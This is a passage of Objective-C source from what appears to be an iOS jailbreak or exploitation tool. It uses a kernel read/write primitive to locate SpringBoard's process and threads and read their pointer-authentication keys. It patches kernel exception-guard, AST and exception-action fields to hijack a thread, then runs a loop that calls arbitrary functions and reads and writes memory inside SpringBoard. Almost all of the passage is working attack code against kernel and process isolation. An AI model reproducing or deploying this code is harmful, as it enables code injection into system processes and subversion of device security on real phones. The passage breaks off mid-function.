 * 1024. All three calls belong to one command, so nothing runs in between.
 */
static BOOL RCDuoGeneralRunLoop(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoGeneralRelease *release, uint64_t milliseconds,
    uint64_t *reason, krw_log_block_t logger, NSError **error) {
    uint64_t ldexpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "ldexp");
    if (!release->usable || !ldexpFn || !milliseconds ||
        milliseconds > RCDuoHoldReleaseSeconds * 1000) {
        if (error) *error = RCError(233,
            @"the main run loop can't be run on this target");
        return NO;
    }
    uint64_t count[2] = {milliseconds, 0};
    uint64_t scale[1] = {(uint64_t)(int64_t)-10};
    uint64_t run[2] = {release->runLoopMode, 0};
    return RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, release->difftimeFn,
            count, 2, NULL, 0, NULL, logger, error,
            @"general-session:loop-count") &&
        RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, ldexpFn, scale, 1,
            NULL, 0, NULL, logger, error, @"general-session:loop-scale") &&
        RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, release->runLoopFn,
            run, 2, NULL, 0, reason, logger, error,
            @"general-session:loop-run");
}

/* How long the thread may be held before the session loop makes a break. */
static double RCDuoHoldAllowed(const RCDuoGeneralRelease *release) {
    if (!release->usable) return RCDuoHoldLimitSeconds;
    if (release->retryAt <= RCDuoHoldBudgetSeconds) return RCDuoHoldBudgetSeconds;
    return release->retryAt < RCDuoHoldLimitSeconds ? release->retryAt
                                                    : RCDuoHoldLimitSeconds;
}

/*
 * How long the live pump lets SpringBoard run before it takes the thread back.
 * Starts at base after a remote call and doubles while no call comes in: an
 * idle live tweak then costs about five stops a second instead of thirty. The
 * limit is also the longest a new call can wait for its turn.
 */
enum { RCDuoLivePumpMaxMs = 200 };
static unsigned RCDuoLivePumpNextSlice(unsigned previous, unsigned base) {
    if (!base) base = 25;
    if (!previous || previous < base) return base;
    return previous >= RCDuoLivePumpMaxMs / 2 ? RCDuoLivePumpMaxMs
                                             : previous * 2;
}

static BOOL RCDuoGeneralSessionLoop(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    pid_t targetPID, krw_log_block_t logger, NSError **error) {
    uint8_t gadgetArg = 0;
    uint64_t gadget = RCDuoFindTargetLoadGadget(&gadgetArg, NULL, error);
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memcpyFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcpy");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                     "_setjmp");
    if (!gadget || !mallocFn || !memcpyFn || !setjmpFn) {
        if (error) *error = RCError(185,
            @"general-session target memory targets were unavailable");
        return NO;
    }

    uint64_t mallocArgs[8] = {0x100, 0, 0, 0, 0, 0, 0, 0};
    uint64_t scratch = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, mallocArgs, 1,
            NULL, 0, &scratch, logger, error,
            @"general-session:scratch-malloc")) {
        return NO;
    }
    if (!scratch) {
        if (error) *error = RCError(186,
            @"general-session target scratch allocation returned NULL");
        return NO;
    }

    RCDuoGeneralRelease release = RCDuoGeneralReleasePrepare(signer, logger);
    BOOL lost = NO;
    gRCDuoHoldLimitActive = YES;

    BOOL workerReadSession = NO;
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *readSessionError = nil;
        workerReadSession = RCDuoWorkerIOReadSessionBegin(gRCDuoWorkerIO,
                                                          &readSessionError);
        if (!workerReadSession) {
            RCLog(logger,
                  @"RC DUO GENERAL_READ_SESSION begun=0 error=%@",
                  readSessionError.localizedDescription ?: @"unknown");
        }
    }

    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.targetPID = targetPID;
    gRCDuoGeneral.ready = YES;
    gRCDuoGeneral.everReady = YES;
    gRCDuoGeneral.active = YES;
    gRCDuoGeneral.failed = NO;
    gRCDuoGeneral.stop = NO;
    gRCDuoGeneral.commandPending = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.generation = atomic_fetch_add_explicit(
        &gRCDuoGeneralGeneration, 1, memory_order_acq_rel) + 1;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);

    unsigned pumpLastMs = 0;
    uint64_t pumpSlices = 0, pumpEarly = 0;

    RCLog(logger,
          @"RC DUO GENERAL_READY pid=%d gadget=0x%016llx arg=x%u",
          (int)targetPID, gadget, (unsigned)gadgetArg);

    for (;;) {
        RCDuoGeneralCommandKind kind = RCDuoGeneralCommandNone;
        char name[256] = {0};
        uint64_t address = 0;
        uint64_t args[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        uint64_t targetAddress = 0;
        void *buffer = NULL;
        size_t size = 0;
        BOOL pumpSlice = NO;
        unsigned pumpMs = 0;

        pthread_mutex_lock(&gRCDuoGeneral.mutex);
        const double holdAllowed = RCDuoHoldAllowed(&release);
        double holdLeft = holdAllowed - RCDuoHeldSeconds();
        while (!gRCDuoGeneral.commandPending && !gRCDuoGeneral.stop &&
               holdLeft > 0) {
            if (gRCDuoGeneral.livePump && release.usable) {
                /* The live pump runs SpringBoard's main run loop between
                 * remote calls. Give a running call sequence a moment to
                 * submit its next command before the thread is released. */
                struct timespec grace = { .tv_sec = 0,
                                          .tv_nsec = 5 * 1000000L };
                pthread_cond_timedwait_relative_np(
                    &gRCDuoGeneral.cond, &gRCDuoGeneral.mutex, &grace);
                holdLeft = holdAllowed - RCDuoHeldSeconds();
                if (gRCDuoGeneral.commandPending || gRCDuoGeneral.stop)
                    break;
                if (holdLeft > 0) {
                    pumpSlice = YES;
                    pumpMs = RCDuoLivePumpNextSlice(pumpLastMs,
                                                    gRCDuoGeneral.livePumpMs);
                }
                break;
            }
            struct timespec wait = {
                .tv_sec = (time_t)holdLeft,
                .tv_nsec = (long)((holdLeft - (time_t)holdLeft) * 1e9),
            };
            pthread_cond_timedwait_relative_np(
                &gRCDuoGeneral.cond, &gRCDuoGeneral.mutex, &wait);
            holdLeft = holdAllowed - RCDuoHeldSeconds();
        }
        if (gRCDuoGeneral.stop) {
            gRCDuoGeneral.commandPending = NO;
            pthread_cond_broadcast(&gRCDuoGeneral.cond);
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            break;
        }
        if (pumpSlice) {
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            uint64_t reason = 0;
            NSError *pumpError = nil;
            const uint64_t pumpStart = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
            BOOL ok = RCDuoGeneralRunLoop(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                &release, pumpMs, &reason, logger, &pumpError);
            BOOL targetLost = !*pendingActive ||
                atomic_load(&gRCDuoTargetLoss) != KRWDuoSessionLossNone;
            if (ok && !targetLost) {
                const uint64_t pumpEnd = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
                pumpLastMs = pumpMs;
                pumpSlices++;
                /* The root run loop serviced the watchdog and any pending UI
                 * work, so this hold starts over. A run loop that returned at
                 * once served nothing: the time held then keeps counting, and
                 * the hold limit checks the main queue for real. */
                if ((pumpEnd - pumpStart) / 1000000ULL >= pumpMs / 2)
                    gRCDuoHeldSinceNs = pumpEnd;
                else
                    pumpEarly++;
                continue;
            }
            NSError *fatal = pumpError ?: RCError(234,
                @"SpringBoard's main run loop stopped while the live pump ran");
            pthread_mutex_lock(&gRCDuoGeneral.mutex);
            gRCDuoGeneral.livePump = NO;
            gRCDuoGeneral.ready = NO;
            gRCDuoGeneral.active = NO;
            if (gRCDuoGeneral.commandPending) {
                gRCDuoGeneral.commandPending = NO;
                gRCDuoGeneral.commandOK = NO;
                RCDuoGeneralStoreErrorLocked((int)fatal.code, fatal);
                gRCDuoGeneral.commandDone = YES;
            }
            pthread_cond_broadcast(&gRCDuoGeneral.cond);
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            lost = YES;
            if (error) *error = fatal;
            break;
        }
        if (holdLeft <= 0) {
            // A command that is already queued stays queued and runs next.
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            NSError *releaseError = nil;
            if (RCDuoGeneralReleaseHold(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, &release, logger, &releaseError)) continue;
            lost = YES;
            if (error) *error = releaseError;
            pthread_mutex_lock(&gRCDuoGeneral.mutex);
            gRCDuoGeneral.ready = NO;
            gRCDuoGeneral.active = NO;
            if (gRCDuoGeneral.commandPending) {
                gRCDuoGeneral.commandPending = NO;
                gRCDuoGeneral.commandOK = NO;
                RCDuoGeneralStoreErrorLocked((int)releaseError.code,
                                             releaseError);
                gRCDuoGeneral.commandDone = YES;
            }
            pthread_cond_broadcast(&gRCDuoGeneral.cond);
            pthread_mutex_unlock(&gRCDuoGeneral.mutex);
            break;
        }
        pumpLastMs = 0;
        kind = gRCDuoGeneral.commandKind;
        memcpy(name, gRCDuoGeneral.name, sizeof(name));
        address = gRCDuoGeneral.address;
        memcpy(args, gRCDuoGeneral.args, sizeof(args));
        targetAddress = gRCDuoGeneral.targetAddress;
        buffer = gRCDuoGeneral.buffer;
        size = gRCDuoGeneral.size;
        gRCDuoGeneral.commandPending = NO;
        gRCDuoGeneral.commandDone = NO;
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);

        BOOL ok = NO;
        NSError *commandError = nil;
        uint64_t result = 0;
        const BOOL timing = RCDuoTimingEnabled();
        const CFAbsoluteTime commandStart =
            timing ? CFAbsoluteTimeGetCurrent() : 0;
        memset(&gRCDuoDispatchTotals, 0, sizeof(gRCDuoDispatchTotals));
        switch (kind) {
            case RCDuoGeneralCommandCallName: {
                uint64_t function = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                              name);
                if (!function) {
                    commandError = RCError(187,
                        [NSString stringWithFormat:
                            @"general-session symbol %s was not local", name]);
                    break;
                }
                ok = RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, function, args, 8, NULL, 0, &result, logger,
                    &commandError, @"general-session:call-name");
                break;
            }
            case RCDuoGeneralCommandCallAddress:
                ok = RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, address, args, 8, NULL, 0, &result, logger,
                    &commandError, @"general-session:call-address");
                break;
            case RCDuoGeneralCommandRead:
                ok = RCDuoGeneralReadTarget(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, gadget, gadgetArg, targetAddress, buffer,
                    size, logger, &commandError);
                break;
            case RCDuoGeneralCommandWrite:
                ok = RCDuoGeneralWriteTarget(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, scratch, setjmpFn, memcpyFn, targetAddress,
                    buffer, size, logger, &commandError);
                break;
            case RCDuoGeneralCommandRunLoop:
                ok = RCDuoGeneralRunLoop(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, &release, args[0], &result, logger,
                    &commandError);
                break;
            default:
                commandError = RCError(188,
                    @"general-session received an unknown command");
                break;
        }

        if (timing) {
            static const char *const kinds[] = {
                "none", "call-name", "call-address", "read", "write",
                "run-loop",
            };
            const unsigned k = (unsigned)kind;
            const RCDuoDispatchTotals t = gRCDuoDispatchTotals;
            /* prepare = A13 thread-options read/write and carrier drain;
             * wait = SpringBoard running the call and the trap coming back. */
            RCLog(logger,
                @"RC DUO GENERAL_CMD kind=%s name=%s bytes=%zu ok=%d dispatches=%u total_ms=%.1f dispatch_ms=%.1f translate_ms=%.1f prepare_ms=%.1f reply_ms=%.1f wait_ms=%.1f",
                k < sizeof(kinds) / sizeof(kinds[0]) ? kinds[k] : "?",
                kind == RCDuoGeneralCommandCallName ? name : "-",
                (kind == RCDuoGeneralCommandRead ||
                 kind == RCDuoGeneralCommandWrite) ? size : (size_t)0,
                ok, t.calls,
                (CFAbsoluteTimeGetCurrent() - commandStart) * 1000.0,
                t.totalMs, t.translateMs, t.prepareMs, t.replyMs, t.waitMs);
        }

        pthread_mutex_lock(&gRCDuoGeneral.mutex);
        gRCDuoGeneral.commandOK = ok;
        gRCDuoGeneral.result = result;
        if (!ok) RCDuoGeneralStoreErrorLocked(commandError.code, commandError);
        else {
            gRCDuoGeneral.errorCode = 0;
            gRCDuoGeneral.errorMessage[0] = '\0';
        }
        // Close the session in the same step that reports the result, so no
        // further command can be queued for a loop that has ended.
        lost = !*pendingActive ||
            atomic_load(&gRCDuoTargetLoss) != KRWDuoSessionLossNone;
        if (lost) {
            gRCDuoGeneral.ready = NO;
            gRCDuoGeneral.active = NO;
            if (error) *error = commandError;
        }
        gRCDuoGeneral.commandDone = YES;
        pthread_cond_broadcast(&gRCDuoGeneral.cond);
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        if (lost) break;
    }
    gRCDuoHoldLimitActive = NO;
    if (pumpSlices) {
        RCLog(logger, @"RC DUO GENERAL_PUMP slices=%llu early=%llu",
              pumpSlices, pumpEarly);
    }
    if (lost) {
        RCLog(logger, @"RC DUO GENERAL_LOST reason=%d held_s=%.1f",
              atomic_load(&gRCDuoTargetLoss), RCDuoHeldSeconds());
    }

    if (workerReadSession) {
        RCDuoWorkerIOReadSessionEnd(gRCDuoWorkerIO, NULL);
    }

    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    gRCDuoGeneral.ready = NO;
    gRCDuoGeneral.active = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    return !lost;
}

static BOOL RCRunDuoRemoteCall(BOOL runOverlay, BOOL runFiveIcon,
                               BOOL runMemoryProbe, BOOL runGeneralSession,
                               BOOL targetNonMain,
                               const char *targetProcessName,
                               void (^progress)(NSInteger),
                               pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    gRCDuoHelperQuarantined = NO;
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall milestone requires an exact supported x1 build");
        return NO;
    }
    // LiveContainer and other arm64 hosts execute PACIA as a no-op. The x1
    // target path switches SpringBoard to canonical NO_PTRAUTH state and needs
    // no local signature, so keep going without a local PAC signer when the
    // self-test reports that mode. The arm64e standalone path is unchanged
    // when the self-test passes.
    uint64_t pacSelfTestValue = 0;
    NSError *pacSelfTestError = nil;
    BOOL localPACSigning = krw_duo_pac_self_test(&pacSelfTestValue,
                                                 &pacSelfTestError);
    if (localPACSigning) {
        RCLog(logger,
              @"RC DUO PAC_SELF_TEST local=1 signed=0x%016llx fallback=0",
              pacSelfTestValue);
    } else {
        RCLog(logger,
              @"RC DUO PAC_SELF_TEST local=0 value=0x%016llx fallback=no-ptrauth reason=%@",
              pacSelfTestValue,
              pacSelfTestError.localizedDescription ?: @"unknown");
    }
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    // Run 49 proved the complete queued handoff with a foreground worker on
    // owned threads. The capability bit describes the controller's local
    // carrier and remains unset. Require the authenticated live worker here
    // so every read, write, and quiesce in this call uses that carrier.
    if (!gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0 ||
        gRCDuoWorkerIO->pendingScriptSequence ||
        gRCDuoWorkerIO->slide != info.kernelSlide ||
        gRCDuoWorkerIO->base != info.kernelBase) {
        if (error) *error = RCError(68,
            @"Duo RemoteCall requires an authenticated worker I/O session on this boot");
        return NO;
    }
    // The new KRW core always provides mapped kernel read/write.

    // Upstream's dynamic resolver proves the live process/task/thread/IPC
    // relationships from the kernelcache-derived PID-hash descriptor. On a
    // 42-bit kernel RemoteCall must be Duo and must stay on the socket carrier:
    // opening the old ANE bulk overlay can change an MTE tag before use.
    NSString *layoutError = nil;
    const BOOL kernel42 = (info.kernelBase >> 40) != 0xffffff;
    if (!RCDemoResolveTarget(&layoutError)) {
        if (kernel42) {
            if (error) *error = RCError(69, [NSString stringWithFormat:
                @"live RemoteCall layout did not resolve: %@",
                layoutError ?: @"unknown error"]);
            return NO;
        }
        RCLog(logger, @"RC DUO dynamic layout unavailable on 39-bit: %@",
              layoutError ?: @"unknown error");
    } else if (kernel42) {
        if (RCDemoCurrentTarget() != RCDemoTargetDuo) {
            if (error) *error = RCError(69,
                @"42-bit RemoteCall did not resolve to the Duo layout");
            return NO;
        }
        if (!krw_uses_socket_carrier()) {
            if (error) *error = RCError(69,
                @"42-bit RemoteCall requires the active socket carrier");
            return NO;
        }
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    mach_port_t selfThreadMach = MACH_PORT_NULL;
    mach_port_t dummyThreadMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint64_t targetListHead = 0, targetPrev = 0, targetExpectedPrev = 0;
    uint32_t targetCtid = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetOriginalOptions = 0;
    uint64_t targetOriginalMachineFlagsWord = 0;
    uint64_t originalActionsPointer = 0;
    uint64_t originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t restoreMachInfo = 0, restoreCode = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    BOOL inheritedStaleActions = NO;
    BOOL actionsMayBeInstalled = NO;
    BOOL dummyMutexSafe = YES;
    BOOL guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO;
    BOOL readSessionOpen = NO, postWakeRestored = NO;
    BOOL firstExceptionReceived = NO, firstExceptionReplied = NO;
    BOOL returnExceptionReceived = NO, returnExceptionReplied = NO;
    BOOL targetParked = NO;
    BOOL postTargetQuiesced = NO;
    BOOL targetNoPtrauthEnabled = NO;
    BOOL machineFlagsLeft = NO;
    RCDuoPACSigner pacSigner;
    RCInitializePACSigner(&pacSigner);
    RCDuoExceptionMessage firstException = {0};
    RCDuoExceptionMessage returnException = {0};
    BOOL success = NO;

    const char *wantedName =
        (targetProcessName && targetProcessName[0]) ? targetProcessName : "SpringBoard";
    const BOOL targetingSpringBoard = strcmp(wantedName, "SpringBoard") == 0;
    gRCProcFindLogger = logger;
    RCLog(logger, @"RC DUO BEGIN target=%s slide=0x%016llx", wantedName, info.kernelSlide);
    if (runOverlay && progress) progress(0);
    pid_t springBoardPID = targetingSpringBoard ? RCTargetPIDFromArguments() : RCDemoPIDForName(wantedName);
    const BOOL springBoardPIDHinted = targetingSpringBoard ? RCTargetPIDWasHinted() : (springBoardPID > 1);
    if (!RCReadSessionBegin(&operationError,
                            @"remote-call discovery")) goto cleanup;
    readSessionOpen = YES;
    const pid_t selfPID = getpid();
    BOOL pairResolved = NO;
    if (springBoardPID > 1 && o->pid_hash_descriptor == 0) {
        // A13 has no PID hash descriptor. Resolve self+target in one allproc
        // walk instead of two (22s + 59s in the measured run).
        if (RCResolveProcPairByPID(selfPID, springBoardPID, info.kernelSlide,
                                   &selfProc, &targetProc,
                                   &operationError)) {
            pairResolved = YES;
        } else if (springBoardPIDHinted) {
            // The cached/default hint is stale; fall back to the name walk.
            operationError = nil;
            springBoardPID = -1;
        } else {
            goto cleanup;
        }
    } else if (!RCResolveProcByPID(selfPID, info.kernelSlide, &selfProc,
                                   &operationError)) {
        goto cleanup;
    }
    if (springBoardPID > 1) {
        if (!pairResolved &&
            !RCResolveProcByPID(springBoardPID, info.kernelSlide,
                                &targetProc, &operationError)) {
            if (!springBoardPIDHinted) goto cleanup;
            operationError = nil;
            springBoardPID = -1;
        }
        if (springBoardPID > 1 && springBoardPIDHinted) {
            char hintName[17] = {0};
            NSError *hintNameError = nil;
            BOOL hintNameOK =
                RCRead(targetProc + o->proc_name, hintName,
                       sizeof(hintName) - 1, &hintNameError,
                       @"target PID hint proc name") &&
                strcmp(hintName, wantedName) == 0;
            if (!hintNameOK) {
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND hint pid=%d was not %s — falling back to name walk",
                      (int)springBoardPID, wantedName);
                springBoardPID = -1;
                operationError = nil;
                if (!selfProc &&
                    !RCResolveProcByPID(selfPID, info.kernelSlide,
                                        &selfProc, &operationError)) {
                    goto cleanup;
                }
                if (!RCResolveProcByName(wantedName, info.kernelSlide,
                                         selfProc, &targetProc,
                                         &springBoardPID, &operationError)) {
                    goto cleanup;
                }
            }
        }
    }
    if (springBoardPID <= 1) {
        // A stale PID hint can fail the pair/target lookup and clear
        // springBoardPID; make sure selfProc is resolved before the name walk.
        if (!selfProc &&
            !RCResolveProcByPID(selfPID, info.kernelSlide,
                                &selfProc, &operationError)) {
            goto cleanup;
        }
        if (!RCResolveProcByName(wantedName, info.kernelSlide,
                                 selfProc,
                                 &targetProc, &springBoardPID,
                                 &operationError)) {
            goto cleanup;
        }
    }
    RCDuoTargetTrackBegin(springBoardPID, wantedName);
    RCDeriveProcTaskOffset(selfProc);
    RCDeriveProcTaskOffset(targetProc);
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    RCDiscoverA13TaskSharedSlideOffset(selfTask, targetTask, logger);
    // The scan may resolve a better shared-slide offset than the static table
    // (e.g. 0x640 vs 0x648 on iPhone16,2/24B156); prefer it for the slide read.
    uint32_t slideOff = TerminusResolvedTaskSharedSlideOffset
        ? TerminusResolvedTaskSharedSlideOffset : o->task_shared_region_slide;
    if (!RCRead32(selfTask + slideOff,
                  &selfSharedCacheSlide, &operationError,
                  @"remote-call self shared-cache slide") ||
        !RCRead32(targetTask + slideOff,
                  &targetSharedCacheSlide, &operationError,
                  @"remote-call target shared-cache slide")) {
        goto cleanup;
    }
    selfThreadMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfThreadMach) ||
        !RCResolvePortKobject(selfTask, selfThreadMach, &selfThread,
                              &operationError)) goto cleanup;

    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName, sizeof(targetName) - 1,
                &operationError, @"target proc name") ||
        strcmp(targetName, wantedName) != 0) {
        if (!operationError) operationError = RCError(40,
            [NSString stringWithFormat:@"kernel PID hash did not resolve %s", wantedName]);
        goto cleanup;
    }
    targetListHead = targetTask + o->task_threads;
    targetExpectedPrev = targetListHead;
    if (!RCReadPointer(targetListHead, &targetThread,
                       &operationError, @"SpringBoard first thread")) {
        goto cleanup;
    }
    if (targetNonMain) {
        uint64_t firstThread = targetThread;
        uint64_t secondThread = 0;
        if (!RCReadPointer(firstThread + o->thread_task_threads, &secondThread,
                           &operationError, @"SpringBoard second thread") ||
            !secondThread) {
            if (!operationError) operationError = RCError(41,
                @"SpringBoard has no non-main target thread");
            goto cleanup;
        }
        targetThread = secondThread;
        /* This kernel's thread_task_threads prev link stores the previous
         * thread pointer for non-first threads (the first thread's prev is
         * the task's thread-list head address). */
        targetExpectedPrev = firstThread;
    }
    if (!RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
        !RCReadPointer(targetThread + o->thread_task_threads + 8,
                       &targetPrev, &operationError,
                       @"SpringBoard target-thread predecessor") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard target-thread ctid")) {
        goto cleanup;
    }
    RCDiscoverThreadROTaskOffset(targetTro, targetTask);
    uint64_t troOwner = 0, troTask = 0;
    if (!RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"thread_ro exception actions") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"target JOP key") ||
        !RCRead64(targetThread + o->thread_options, &targetOriginalOptions,
                  &operationError, @"target original thread options") ||
        !RCRead64(targetThread + o->thread_machine_flags,
                  &targetOriginalMachineFlagsWord, &operationError,
                  @"target original machine flags") ||
        RCCanonicalize(troOwner) != RCCanonicalize(targetThread) ||
        RCCanonicalize(troTask) != RCCanonicalize(targetTask) ||
        RCCanonicalize(targetPrev) != RCCanonicalize(targetExpectedPrev) ||
        targetCtid == 0) {
        RCLog(logger,
              @"RC DUO TARGET_SELECT nonMain=%d target=0x%016llx targetC=0x%016llx targetTask=0x%016llx owner=0x%016llx ownerC=0x%016llx troTask=0x%016llx troTaskC=0x%016llx prev=0x%016llx prevC=0x%016llx expectedPrev=0x%016llx expectedPrevC=0x%016llx ctid=0x%08x",
              targetNonMain, targetThread, RCCanonicalize(targetThread),
              targetTask, troOwner, RCCanonicalize(troOwner), troTask,
              RCCanonicalize(troTask), targetPrev,
              RCCanonicalize(targetPrev), targetExpectedPrev,
              RCCanonicalize(targetExpectedPrev), targetCtid);
        if (!operationError) operationError = RCError(41,
            @"SpringBoard target-thread snapshot did not match");
        goto cleanup;
    }
    BOOL originalActionPortsClear = YES;
    if (o->exception_action_size >= sizeof(uint64_t)) {
        if (!RCExceptionActionPortsAreClear(
                originalActionsPointer, masks, o->exception_action_size,
                &originalActionPortsClear, &operationError,
                @"original target exception actions")) goto cleanup;
    } else if (originalActionsPointer != 0) {
        originalActionPortsClear = NO;
    }
    if (!originalActionPortsClear &&
        !(targetOriginalMachineFlagsWord &
          RCArmMachineThreadDisableUserJOP)) {
        operationError = RCError(59,
            @"target thread had unrecognized pre-existing exception actions");
        goto cleanup;
    }
    if (!originalActionPortsClear) {
        /* A previous RemoteCall process may have exited after restoring the
         * thread but before its null-port TRO rotation completed. The
         * persistent x1 state-mode bit is the provenance marker that lets the
         * next launch safely replace that stale action through XNU. */
        inheritedStaleActions = YES;
        RCLog(logger,
            @"RC DUO HANDLER stale_action=0x%016llx provenance=no-ptrauth replacing=1",
            originalActionsPointer);
    } else if (originalActionsPointer != 0) {
        RCLog(logger,
            @"RC DUO HANDLER allocated_actions=1 selected_ports=clear");
    }
    if ((targetRopKey | targetJopKey) == 0) {
        operationError = RCError(60, @"target PAC keys were both zero");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109,
            @"target thread was already handling a Mach exception");
        goto cleanup;
    }

    // Snapshot and validate every value needed to arm the guard before the
    // TRO handoff.  After the helper returns, the slow carrier performs only
    // writes to the task/thread objects and never dereferences the captured
    // threads_ro allocation until the target is parked on our exception port.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63,
            @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    BOOL exactGuardWrites = krw_uses_socket_carrier();
    BOOL guardMonotonic = NO;
    BOOL guardSnapshotReady = RCGuardPrepareSnapshot(
        exactGuardWrites, originalMachInfo, originalCode, machInfo, guardCode,
        &restoreMachInfo, &restoreCode, &guardMonotonic);
    RCLog(logger,
